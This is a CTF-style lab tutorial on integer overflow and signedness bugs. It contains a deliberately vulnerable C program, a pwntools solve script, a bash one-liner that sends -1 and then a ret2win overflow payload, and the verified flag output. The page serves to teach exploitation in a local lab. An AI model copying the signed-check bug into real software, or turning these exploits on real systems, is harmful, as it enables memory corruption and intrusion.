# Integer overflow and signedness bugs

> **Category:** PWN · Memory errors · **Difficulty:** Beginner → Intermediate · **Owner:** P3 · **Lab demo:** `solves/s07_integer_overflow.py` (verified ✔, see [RESULTS.md](../../scripts/lab/RESULTS.md))
> **Related:** [ret2win (stack overflow to a win function)](../ret2win/README.md) · [Stack variable overwrite](../stack-variable-overwrite/README.md)
> **Practice first:** exercise P07 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview

- **What:** A size/length check is done with one integer type and the value is used with another (signed vs unsigned, 32 vs 64 bit, multiplication wrap).
- **Objective:** Pass the check with a value that becomes huge (or negative) where it is used.
- **Concepts:** Two's complement, implicit casts, wrap-around.
- **Typical difficulty:** Beginner to Intermediate.

## Recognition

- Prompts asking for a length/quantity/index.
- `int len; if (len > MAX) reject; read(..., len)` (signed check, unsigned use).
- Negative numbers accepted; prices × quantities; `size * count` allocations.

## Prerequisites

- -1 as size_t = 0xffffffffffffffff.
- 32-bit wrap: 0x100000000 → 0.
- Negative array index reads/writes before the buffer.

## Tools

| Tool | When / why | Key command |
|---|---|---|
| objdump / Ghidra | Read vuln(): buffer size, input call, win() | `objdump -d -M intel ./chall \| less` |
| gdb + pwndbg/GEF | See registers/stack at the crash, check offsets | `gdb ./chall` → `cyclic 200` → `r` → `cyclic -l $rsp` |
| pwntools | Talk to the process/server, pack addresses, find gadgets | `from pwn import *; p64(addr); process('./chall')` |

### Scripts and automation

- `challenges/pwn/scripts/pwn_triage.py ./chall` (protections, dangerous calls, win symbols, gadgets, suggested technique)
- `challenges/pwn/scripts/find_offset.py ./chall` (static) or `--cyclic` (crash + core file)

## Solving workflow

1. Find every number you control and where it is checked vs used.
2. Try boundary values: -1, 0, 2^31−1, 2^31, 2^32, huge.
3. When the check passes but the use is large, it becomes a normal overflow: continue as [ret2win](../ret2win/README.md).
4. If a negative index is used, compute which memory it reaches.

## Worked example (verified in the local lab)

The program asks for a length ≤ 64 (signed `int` check) and then reads that many bytes as `size_t`.

Challenge files (`public/07/`): `07_integer_overflow.c`, `chall`, `common.h`, `flag.txt`

<!-- BEGIN lab-source src/07_integer_overflow.c -->
_Vulnerable code: `challenges/pwn/scripts/lab/src/07_integer_overflow.c`_

```c
#define WITH_FLAG_FUNCTION
#include "common.h"
/* Signed length check, unsigned use: -1 passes "len <= 64" and becomes a huge read size. */
void win(void) { puts("Length checks are hard."); print_flag(); exit(0); }

/* reads up to n bytes, one at a time, stopping early at end of input */
void read_n(char *dst, size_t n) {
    for (size_t i = 0; i < n; i++)
        if (read(0, &dst[i], 1) != 1) break;
}

void vuln(void) {
    char buf[64];
    int len;
    printf("How many bytes will you send (max 64)? ");
    if (scanf("%d", &len) != 1) exit(1);
    getchar();
    if (len > 64) { puts("Too long!"); exit(1); }
    printf("Send %d bytes: ", len);
    read_n(buf, (size_t)len);          /* (size_t)-1 = 0xffffffffffffffff */
}

int main(void) { setup(); vuln(); puts("Bye."); return 0; }
```
<!-- END lab-source src/07_integer_overflow.c -->

<!-- BEGIN demo-code s07 -->
_File: `challenges/pwn/scripts/lab/solves/s07_integer_overflow.py`_

```python
"""07 Integer overflow: `int len` is checked with `len > 64`, then passed to read() as size_t. -1 passes."""
from common import start, chall, step, show, done, find_flag, buffer_offset, protections
from pwn import p64, ROP

elf, path, _ = chall("07")
show("protections", protections(elf))
off = buffer_offset(path)
step("Send length -1: signed check (-1 <= 64) passes; read() receives (size_t)-1")
payload = b"A" * off + p64(ROP(elf).find_gadget(["ret"])[0]) + p64(elf.symbols["win"])
_, io = start("07")
io.sendlineafter(b"64)? ", b"-1")
io.recvuntil(b"bytes: ")
io.send(payload)
io.shutdown("send")                     # read() returns when the input ends
out = io.recvall(timeout=3)
show("program output", out)
done(find_flag(out))
```
<!-- END demo-code s07 -->

Output of the verified run:

<!-- BEGIN demo-output s07 -->
```text
$ python3 solves/s07_integer_overflow.py
protections: arch=amd64 RELRO=Partial canary=False NX=True PIE=False
    disassembly: 4014b3:	lea    rax,[rbp-0x40]  ->  buffer at rbp-0x40
[*] Send length -1: signed check (-1 <= 64) passes; read() receives (size_t)-1
    program output: b'Length checks are hard.\nFLAG{minus_one_is_very_large}\n\n'
[+] FLAG: FLAG{minus_one_is_very_large}
```
<!-- END demo-output s07 -->

**Why it works:** -1 satisfies `len > 64 == false`, and the cast makes the read limit 2^64−1, so the overflow reaches the return address.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s07 -->
_File: `challenges/pwn/scripts/lab/solves/s07_integer_overflow.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 07 Integer overflow from a Kali terminal: answer -1 to the length prompt, then send an overflow payload.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
cd ../public/07
off=$(( $(objdump -d -M intel ./chall | awk '/<vuln>:/,/^$/' | grep -B3 'call.*<read_n>' | grep -o 'rbp-0x[0-9a-f]*' | head -1 | cut -d- -f2) + 8 ))   # buffer passed to read_n
win=$(nm ./chall | awk '$3=="win"{print "0x"$1}')
ret=$(ROPgadget --binary ./chall --only ret | awk '/: ret$/ && !f {print $1; f=1}')
echo "[*] offset $off, win $win"
{ echo -1; python3 -c "import sys,struct; sys.stdout.buffer.write(b'A'*$off + struct.pack('<QQ', $ret, $win))"; } | ./chall | tee /tmp/o07 | tail -2
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o07 | head -1)"
```
<!-- END demo-kali s07 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s07 -->
```text
$ bash solves/s07_integer_overflow.sh
[*] offset 72, win 0x00000000004013a8
FLAG{minus_one_is_very_large}

[+] FLAG: FLAG{minus_one_is_very_large}
```
<!-- END demo-kali-output s07 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends

- Passing `-1` to `read()` directly in your own tests: the kernel rejects a size that large (EFAULT); the bug only works when the program copies byte by byte or the size is moderate.
- Forgetting to end input (`shutdown('send')`) when the program reads until EOF.

### Advanced techniques and variations

- Allocation size overflow (`malloc(n * size)` wraps small, then a big write).
- Truncation (`unsigned short len = strlen(x)`).

## Quick reference

| Clue / situation | First action |
|---|---|
| Length prompt + signed check | Send -1 |
| n*size allocation | Make the product wrap |
